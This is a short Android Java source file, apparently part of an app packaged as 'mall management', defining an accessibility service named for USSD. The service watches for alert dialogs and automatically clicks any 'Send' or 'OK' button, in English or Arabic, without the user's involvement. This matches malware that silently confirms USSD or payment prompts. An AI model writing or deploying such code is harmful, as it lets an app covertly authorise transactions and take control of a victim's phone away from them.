package com.mall.management;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.List;

public class USSDAccessibilityService extends AccessibilityService {

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            if (event.getClassName() != null && 
                event.getClassName().toString().contains("AlertDialog")) {
                AccessibilityNodeInfo rootNode = getRootInActiveWindow();
                if (rootNode != null) {
                    String[] buttonTexts = {"Send", "OK", "إرسال", "موافق", "SEND"};
                    for (String text : buttonTexts) {
                        List<AccessibilityNodeInfo> buttons = rootNode.findAccessibilityNodeInfosByText(text);
                        for (AccessibilityNodeInfo button : buttons) {
                            button.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        }
                    }
                }
            }
        }
    }

    @Override
    public void onInterrupt() {}

    @Override
    protected void onServiceConnected() {
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED | 
                         AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
        setServiceInfo(info);
    }
}
